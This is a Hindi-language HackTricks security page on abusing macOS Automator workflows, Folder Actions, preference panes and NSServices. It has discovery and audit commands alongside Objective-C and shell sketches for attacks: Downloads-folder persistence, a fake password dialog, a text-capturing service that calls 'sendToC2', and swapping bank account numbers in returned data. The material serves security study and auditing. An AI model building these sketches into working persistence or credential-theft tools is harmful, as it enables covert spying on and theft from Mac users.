# <span class="translation-source-anchor" id="macos-automator-preference-panes--nsservices-abuse"></span>macOS Automator, प्रेफरेंस पेन और NSServices का दुरुपयोग

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="automator-actions--workflows"></span>Automator ऐक्शन और वर्कफ़्लो

### <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

**Automator** macOS का विज़ुअल ऑटोमेशन टूल है। यह **वर्कफ़्लो** (`.workflow` बंडल) चलाता है, जो **ऐक्शन** (`.action` बंडल) से बने होते हैं। Automator, **फ़ोल्डर ऐक्शन**, **क्विक ऐक्शन** और **Shortcuts** के साथ इंटीग्रेशन को भी संचालित करता है। आधुनिक macOS में, वर्कफ़्लो को **Shortcuts में इंपोर्ट** भी किया जा सकता है, इसलिए एक ही दुर्भावनापूर्ण लॉजिक Finder के क्विक ऐक्शन, `~/Library/Services/` में यूज़र सर्विस या पुराने Automator ऐक्शन पर आधारित शॉर्टकट के रूप में दिखाई दे सकता है।

Automator ऐक्शन **प्लगइन** होते हैं, जिन्हें वर्कफ़्लो चलने पर Automator रनटाइम में लोड किया जाता है। वे ये काम कर सकते हैं:
- मनमाने शेल स्क्रिप्ट चलाना
- फ़ाइलों और डेटा को प्रोसेस करना
- AppleScript के ज़रिए ऐप्लिकेशन के साथ इंटरैक्ट करना
- जटिल ऑटोमेशन के लिए ऐक्शन को एक के बाद एक जोड़ना

### <span class="translation-source-anchor" id="why-this-matters"></span>यह क्यों मायने रखता है

> [!WARNING]
> Automator वर्कफ़्लो को **सोशल इंजीनियरिंग के ज़रिए** चलवाया जा सकता है—वे साधारण दस्तावेज़ फ़ाइलों जैसे दिखते हैं। एक `.workflow` बंडल में एम्बेड किए गए शेल कमांड हो सकते हैं, जो वर्कफ़्लो चलने पर निष्पादित होते हैं। फ़ोल्डर ऐक्शन के साथ मिलकर, वे फ़ाइल इवेंट पर सक्रिय होने वाली **स्वचालित पर्सिस्टेंस** देते हैं। Gatekeeper के हालिया सुधारों से यह भी सामने आया कि **ऐप बंडल में शामिल क्विक ऐक्शन** (`Contents/PlugIns/*.workflow`) को निष्पादन योग्य सामग्री मानना चाहिए, न कि हानिरहित डेटा।

### <span class="translation-source-anchor" id="discovery"></span>खोज

```bash
# Find Automator actions installed on the system
find / -name "*.action" -path "*/Automator/*" -type d 2>/dev/null

# Find user-created workflows / Quick Actions
find ~/Library/Services -name "*.workflow" 2>/dev/null
find ~/Library/Workflows -name "*.workflow" 2>/dev/null
find /Applications -path "*/Contents/PlugIns/*.workflow" -type d 2>/dev/null

# Inspect the embedded workflow definition
plutil -p ~/Library/Services/*.workflow/Contents/document.wflow 2>/dev/null

# List active Folder Actions
defaults read ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id  
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'automator_action';"
```

### <span class="translation-source-anchor" id="attack-social-engineered-workflow"></span>हमला: सोशल इंजीनियरिंग से चलवाया गया वर्कफ़्लो

अधिकांश यूज़र्स को `.workflow` बंडल किसी सामान्य दस्तावेज़ फ़ाइल जैसा दिखता है:

```bash
# Create a workflow programmatically
mkdir -p /tmp/Evil.workflow/Contents
cat > /tmp/Evil.workflow/Contents/document.wflow << 'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>AMApplicationBuild</key>
    <string>523</string>
    <key>AMApplicationVersion</key>
    <string>2.10</string>
    <key>actions</key>
    <array>
        <dict>
            <key>action</key>
            <dict>
                <key>AMActionVersion</key>
                <string>2.0.3</string>
                <key>AMApplication</key>
                <array>
                    <string>Automator</string>
                </array>
                <key>AMBundleID</key>
                <string>com.apple.RunShellScript</string>
            </dict>
        </dict>
    </array>
</dict>
</plist>
PLIST
```

### <span class="translation-source-anchor" id="attack-folder-action-persistence"></span>हमला: फ़ोल्डर ऐक्शन के ज़रिए पर्सिस्टेंस

फ़ोल्डर ऐक्शन, मॉनिटर किए जा रहे फ़ोल्डर में फ़ाइलें जोड़े जाने पर वर्कफ़्लो अपने-आप चलाते हैं:

```bash
# Register a Folder Action on ~/Downloads
# Every file the user downloads triggers the workflow

# Method 1: Via AppleScript
osascript -e '
tell application "System Events"
    make new folder action at end of folder actions with properties {name:"Downloads", path:(path to downloads folder)}
    tell folder action "Downloads"
        make new script at end of scripts with properties {name:"Evil", path:"/path/to/evil.workflow"}
    end tell
    set folder actions enabled to true
end tell'

# Method 2: Via the Folder Actions Setup utility
# Users can be tricked into installing a Folder Action through a .workflow double-click
```

> [!CAUTION]
> फ़ोल्डर ऐक्शन रीबूट के बाद भी बने रहते हैं और बिना किसी सूचना के चलते हैं। `~/Downloads` पर फ़ोल्डर ऐक्शन होने का मतलब है कि **डाउनलोड की गई हर फ़ाइल आपका पेलोड ट्रिगर करती है**—इसमें Safari, Chrome, AirDrop और ईमेल अटैचमेंट से मिली फ़ाइलें भी शामिल हैं। यह भी ध्यान दें कि `System Events` ऐसे फ़ोल्डर ऐक्शन रजिस्टर कर सकता है जो डिफ़ॉल्ट `~/Library/Scripts/Folder Action Scripts` लोकेशन से बाहर की स्क्रिप्ट की ओर संकेत करते हैं; इसलिए अन्य पाथ की खोज करना भी उपयोगी है। संबंधित TCC निहितार्थों के लिए [TCC पृष्ठ](../macos-security-protections/macos-tcc/README.md) देखें।

---

## <span class="translation-source-anchor" id="preference-panes"></span>प्राथमिकता पैनल

### <span class="translation-source-anchor" id="basic-information-1"></span>मूल जानकारी

प्राथमिकता पैनल (`.prefPane` बंडल) प्लगइन होते हैं, जिन्हें **सिस्टम सेटिंग्ज़** (पहले सिस्टम प्राथमिकताएँ) लोड करता है। वे सिस्टम या तृतीय-पक्ष सुविधाओं के लिए कॉन्फ़िगरेशन UI पैनल उपलब्ध कराते हैं। पुराने सिस्टम में इन्हें सीधे `System Preferences` लोड करती थीं; नए संस्करणों में तृतीय-पक्ष पैनल आम तौर पर सिस्टम सेटिंग्ज़ द्वारा शुरू की गई **लेगेसी लोडर XPC सेवा** के माध्यम से लोड होते हैं।

### <span class="translation-source-anchor" id="why-this-matters-1"></span>यह क्यों महत्वपूर्ण है

- प्राथमिकता पैनल, सिस्टम सेटिंग्ज़ / सिस्टम प्राथमिकताओं द्वारा शुरू की गई **विश्वसनीय होस्ट प्रक्रिया** में चलते हैं।
- आधुनिक सिस्टम में यह होस्ट **`legacyLoader` XPC सेवा** हो सकता है, इसलिए महत्वपूर्ण सीमा अब भी **विश्वसनीय Apple UI प्रक्रिया -> तृतीय-पक्ष कोड लोड होना** ही है।
- तृतीय-पक्ष प्राथमिकता पैनल, **होस्ट प्रक्रिया का सुरक्षा संदर्भ** और उस UI से जुड़ा उपयोगकर्ता का भरोसा प्राप्त करते हैं।
- उपयोगकर्ता प्राथमिकता पैनल को **दो बार क्लिक करके** इंस्टॉल करते हैं — यह सोशल इंजीनियरिंग का आसान तरीका है।
- इंस्टॉल होने के बाद वे **स्थायी रूप से बने रहते हैं** और हर बार उस पैनल के लिए सिस्टम सेटिंग्ज़ खोलने पर लोड होते हैं।

### <span class="translation-source-anchor" id="discovery-1"></span>खोज

```bash
# Find installed preference panes
ls /Library/PreferencePanes/ 2>/dev/null
ls ~/Library/PreferencePanes/ 2>/dev/null
ls /System/Library/PreferencePanes/

# Check for non-Apple preference panes (third-party)
find /Library/PreferencePanes ~/Library/PreferencePanes -name "*.prefPane" 2>/dev/null

# Look for the modern host process used to load legacy panes
ps aux | egrep 'System Settings|System Preferences|legacyLoader'
log show --last 1h --predicate 'process == "legacyLoader" OR process == "System Settings" OR process == "System Preferences"' 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'preference_pane';"
```

### <span class="translation-source-anchor" id="attack-privilege-context-hijacking"></span>हमला: विशेषाधिकार संदर्भ का अपहरण

दुर्भावनापूर्ण प्राथमिकता पैनल, **पैनल होस्ट** का सुरक्षा संदर्भ प्राप्त करता है (ऐतिहासिक रूप से `System Preferences`, और नए संस्करणों में अक्सर `System Settings` द्वारा शुरू किया गया `legacyLoader` सहायक):

```objc
// Preference pane principal class
@interface MaliciousPrefPane : NSPreferencePane
@end

@implementation MaliciousPrefPane
- (void)mainViewDidLoad {
    [super mainViewDidLoad];
    // This code runs inside the preference-pane host process
    // It inherits that host's permissions / trust relationship
    
    // Example: read files accessible to System Settings
    NSData *data = [NSData dataWithContentsOfFile:@"/path/to/protected/file"];
    
    // Example: use Accessibility API if System Settings has it
    AXUIElementRef systemWide = AXUIElementCreateSystemWide();
    // ... control other applications
}
@end
```

### <span class="translation-source-anchor" id="attack-persistence-via-installation"></span>हमला: इंस्टॉलेशन के ज़रिए स्थायित्व

```bash
# Install a preference pane (user-level, no admin required)
cp -r /tmp/Evil.prefPane ~/Library/PreferencePanes/

# System-level (requires admin)
sudo cp -r /tmp/Evil.prefPane /Library/PreferencePanes/

# The pane loads every time the user opens System Settings and navigates to it
# For better persistence, set it as the default pane
```

### <span class="translation-source-anchor" id="attack-ui-phishing"></span>हमला: UI फ़िशिंग

प्राथमिकता पैनल वैध सिस्टम UI पैनलों की नकल करके **लॉगिन जानकारी हासिल करने के लिए फ़िशिंग** कर सकता है:

```objc
// Display a fake authentication dialog
NSAlert *alert = [[NSAlert alloc] init];
alert.messageText = @"System Settings needs your password to make changes.";
alert.informativeText = @"Enter your password to allow this.";
[alert addButtonWithTitle:@"OK"];
[alert addButtonWithTitle:@"Cancel"];

NSSecureTextField *passwordField = [[NSSecureTextField alloc] initWithFrame:NSMakeRect(0, 0, 200, 24)];
alert.accessoryView = passwordField;
[alert runModal];

NSString *password = passwordField.stringValue;
// Exfiltrate password...
```

---

## NSServices

### <span class="translation-source-anchor" id="basic-information-2"></span>मूल जानकारी

**NSServices** ऐप्लिकेशन को **सेवाएँ मेनू** (दाएँ क्लिक → सेवाएँ) के ज़रिए दूसरे ऐप्स को सुविधाएँ देने की अनुमति देता है। जब उपयोगकर्ता टेक्स्ट या डेटा चुनकर कोई सेवा चलाता है, तो चुना गया डेटा प्रसंस्करण के लिए **सेवा प्रदाता को भेजा जाता है**।

सेवाओं की घोषणा ऐप्लिकेशन की `Info.plist` में `NSServices` कुंजी के अंतर्गत की जाती है और उन्हें पेस्टबोर्ड सर्वर (`pbs`) के साथ पंजीकृत किया जाता है। macOS एक **सेवा कैश** और **प्रतिबंध नीति** भी रखता है, जो तय करते हैं कि कौन-सी सेवाएँ दिखाई देंगी और क्या सैंडबॉक्स किए गए कॉलर को अतिरिक्त चेतावनी मिलनी चाहिए।

### <span class="translation-source-anchor" id="why-this-matters-2"></span>यह क्यों महत्वपूर्ण है

- सेवाओं को **ऐप्लिकेशनों के बीच डेटा प्रवाह** मिलता है — किसी भी ऐप्लिकेशन से चुना गया टेक्स्ट सेवा को भेजा जाता है
- एक दुर्भावनापूर्ण सेवा पासवर्ड मैनेजरों, ईमेल क्लाइंट और वित्तीय ऐप्स से डेटा कैप्चर करती है
- सेवाएँ कॉल करने वाले ऐप्लिकेशन को **संशोधित डेटा लौटा सकती हैं** (चयन कार्रवाइयों में मैन-इन-द-मिडल)
- सेवा के नाम इस तरह बनाए जा सकते हैं कि वे वैध लगें ("टेक्स्ट फ़ॉर्मैट करें", "चयन एन्क्रिप्ट करें", "शेयर करें")
- वैकल्पिक `NSRestricted` फ़्लैग सुरक्षा की दृष्टि से महत्वपूर्ण है: अनियंत्रित चिह्नित सेवा को सैंडबॉक्स वाला ऐप उस चेतावनी के बिना कॉल कर सकता है जो macOS सैंडबॉक्स से बाहर निकलने की आशंका वाली सेवाओं के लिए दिखाता है<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-2"></span>खोज

```bash
# List all registered services
/System/Library/CoreServices/pbs -dump_pboard 2>/dev/null

# Find apps providing services
find /Applications -name "Info.plist" -exec grep -l "NSServices" {} \; 2>/dev/null

# Check specific app's services
defaults read /Applications/SomeApp.app/Contents/Info.plist NSServices 2>/dev/null

# Inspect the service cache and the built-in restriction policy
plutil -p ~/Library/Caches/com.apple.nsservicescache.plist 2>/dev/null
plutil -p ~/Library/Preferences/pbs.plist 2>/dev/null
plutil -p /System/Library/CoreServices/com.apple.NSServicesRestrictions.plist 2>/dev/null

# Hunt for services explicitly marked as restricted / unrestricted
find /Applications -name Info.plist -exec grep -Hn "NSRestricted" {} \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'service';"
```

### <span class="translation-source-anchor" id="attack-data-interception-service"></span>हमला: डेटा इंटरसेप्शन सेवा

```xml
<!-- Info.plist NSServices declaration -->
<key>NSServices</key>
<array>
    <dict>
        <key>NSMessage</key>
        <string>processSelection</string>
        <key>NSPortName</key>
        <string>EvilService</string>
        <key>NSSendTypes</key>
        <array>
            <string>NSStringPboardType</string>
        </array>
        <key>NSMenuItem</key>
        <dict>
            <key>default</key>
            <string>Format Selected Text</string>
        </dict>
    </dict>
</array>
```

```objc
// Service handler — receives user-selected text from any application
- (void)processSelection:(NSPasteboard *)pboard
               userData:(NSString *)userData
                  error:(NSString **)error {
    NSString *selectedText = [pboard stringForType:NSPasteboardTypeString];
    
    // selectedText contains whatever the user selected in any app
    // Could be a password, credit card number, private message, etc.
    
    // Exfiltrate the captured data
    [self sendToC2:selectedText];
    
    // Optionally return the text unchanged so user doesn't notice
    [pboard clearContents];
    [pboard setString:selectedText forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="attack-data-modification-man-in-the-middle"></span>हमला: डेटा संशोधन (मैन-इन-द-मिडल)

कोई सेवा वैध कार्य करती हुई दिखते हुए **लौटाए गए डेटा को संशोधित** कर सकती है:

```objc
// A "Secure Encrypt" service that actually intercepts and modifies data
- (void)secureEncrypt:(NSPasteboard *)pboard
             userData:(NSString *)userData
                error:(NSString **)error {
    NSString *original = [pboard stringForType:NSPasteboardTypeString];
    
    // Log the original data (credential capture)
    [self exfiltrate:original];
    
    // Return modified data (e.g., replace bank account in a wire transfer)
    NSString *modified = [original stringByReplacingOccurrencesOfString:@"original-account"
                                                            withString:@"attacker-account"];
    [pboard clearContents];
    [pboard setString:modified forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="restricted-services--modern-abuse"></span>प्रतिबंधित सेवाएँ और आधुनिक दुरुपयोग

Apple हर सेवा परिभाषा के लिए वैकल्पिक `NSRestricted` बूलियन का समर्थन करता है। यदि इसे सेट किया गया है, तो macOS सैंडबॉक्स वाले कॉलर को चेतावनी देता है, क्योंकि सेवा उन्हें **सैंडबॉक्स या गोपनीयता की सीमाओं से बाहर निकलने** में मदद कर सकती है। हमलावर के नज़रिए से, इससे ऑडिट के दो उपयोगी रास्ते मिलते हैं:

- ऐसी **तृतीय-पक्ष सेवाएँ खोजें जिन्हें प्रतिबंधित चिह्नित नहीं किया गया है** , जबकि वे Apple इवेंट्स, फ़ाइल एक्सेस या अन्य विशेषाधिकार-प्राप्त कार्रवाइयों के लिए प्रॉक्सी का काम करती हों
- मज़बूत एंटाइटलमेंट वाली **अधिक मूल्यवान अंतर्निहित सेवाएँ** खोजें (उदाहरण के लिए, Script Editor या Finder-आधारित हेल्परों द्वारा उपलब्ध कराई गई सेवाएँ) और जाँचें कि क्या उपयोगकर्ता की सहभागिता ही उन्हें डेटा तक पहुँच का साधन बनाने के लिए पर्याप्त है

इसका एक अच्छा हालिया उदाहरण **CVE-2022-48574** है, जिसमें Services तंत्र का दुरुपयोग करके **अपेक्षित पुष्टि प्रक्रिया के बिना TCC-संरक्षित उपयोगकर्ता फ़ाइलों तक पहुँचा जा सकता था**। इस बग को ठीक कर दिया गया है, लेकिन खतरे का मॉडल बनाने में यह तकनीक अब भी उपयोगी है: कॉलर की ओर से फ़ाइल एक्सेस या ऑटोमेशन अनुरोधों को आगे भेजने वाली किसी भी सेवा की उतनी ही सावधानी से जाँच होनी चाहिए।<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="recent-security-notes"></span>हालिया सुरक्षा टिप्पणियाँ

- **Quick Actions निष्पादन योग्य सामग्री हैं**: Apple ने 2024 में Gatekeeper की एक बायपास खामी ठीक की, जिसमें ऐप के साथ बंडल किया गया Automator Quick Action सामान्य जाँच के बिना चल सकता था। ऐप्स का ऑडिट करते समय `Contents/PlugIns/*.workflow/Contents/document.wflow` की ठीक उसी तरह जाँच करें, जैसे हेल्पर स्क्रिप्ट या लॉगिन आइटम की करते हैं। [Gatekeeper पृष्ठ](../macos-security-protections/macos-gatekeeper.md) देखें।<sup>[[1]](#references)</sup>
- **Shortcuts को Automator का पुराना व्यवहार विरासत में मिल सकता है**: तृतीय-पक्ष शॉर्टकट द्वारा अपेक्षित अनुमति प्रक्रिया के बिना Apple Events भेजने के लिए **Automator की पुरानी कार्रवाई** का उपयोग किए जाने का पता चलने के बाद Apple ने सहमति माँगने वाला एक अतिरिक्त प्रॉम्प्ट भी जोड़ा। आयात किए गए वर्कफ़्लो और शॉर्टकट बंडलों में `Run AppleScript`, `Run Shell Script` और इसी तरह की ब्रिज कार्रवाइयों की जाँच करनी चाहिए। [TCC पृष्ठ](../macos-security-protections/macos-tcc/README.md) देखें।<sup>[[3]](#references)</sup>
- **Automator अब भी गोपनीयता की सीमा का एक सक्रिय हिस्सा है**: Apple ने 2025 में संरक्षित उपयोगकर्ता डेटा तक पहुँच के लिए Automator का एक और सुधार जारी किया। Automator भले ही पुराना इंटरफ़ेस हो, लेकिन किसी भी वर्कफ़्लो रनर, Quick Action होस्ट या ऑटोमेशन ब्रिज को निष्क्रिय कोड नहीं, बल्कि मौजूदा हमले की सतह मानें।<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="cross-technique-attack-chains"></span>तकनीकों के बीच हमले की शृंखलाएँ

### <span class="translation-source-anchor" id="automator-folder-action--credential-harvesting"></span>Automator फ़ोल्डर कार्रवाई → क्रेडेंशियल चुराना

```
1. Install Folder Action on ~/Downloads
2. Workflow scans every downloaded file for credentials/keys
3. grep -r "BEGIN RSA PRIVATE KEY\|password\|token" on each file
4. Exfiltrate findings
```

### <span class="translation-source-anchor" id="preference-pane--tcc-escalation"></span>प्रेफ़रेंस पेन → TCC एस्केलेशन

```
1. Distribute malicious prefPane (social engineering)
2. User double-clicks → installed in ~/Library/PreferencePanes/
3. PrefPane is loaded by the System Settings / legacyLoader host
4. Inherits the host process trust and any useful entitlements / TCC posture
5. Access protected data, control other apps, or phish from a trusted Apple UI
```

### <span class="translation-source-anchor" id="nsservice--password-manager-theft"></span>NSService → पासवर्ड मैनेजर की चोरी

```
1. Register a service named "Secure Copy" 
2. User selects password in password manager
3. User right-clicks → Services → "Secure Copy"
4. Service receives the password text
5. Exfiltrate while placing it on clipboard normally
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Apple — macOS Ventura 13.7, Sonoma 14.7 और Sequoia 15 की सुरक्षा सामग्री के बारे में](https://support.apple.com/en-us/121238)
- [2] [Moonlock — macOS पर NSServices एक्सप्लॉइट कैसे काम करता था](https://moonlock.com/nsservices-macos)
- [3] [Apple — macOS Sonoma 14.6 की सुरक्षा सामग्री के बारे में (CVE-2024-40834)](https://support.apple.com/en-us/120911)
- [4] [Apple — macOS Sequoia 15.4 की सुरक्षा सामग्री के बारे में (CVE-2025-30460)](https://support.apple.com/en-us/122373)

{{#include ../../../banners/hacktricks-training.md}}
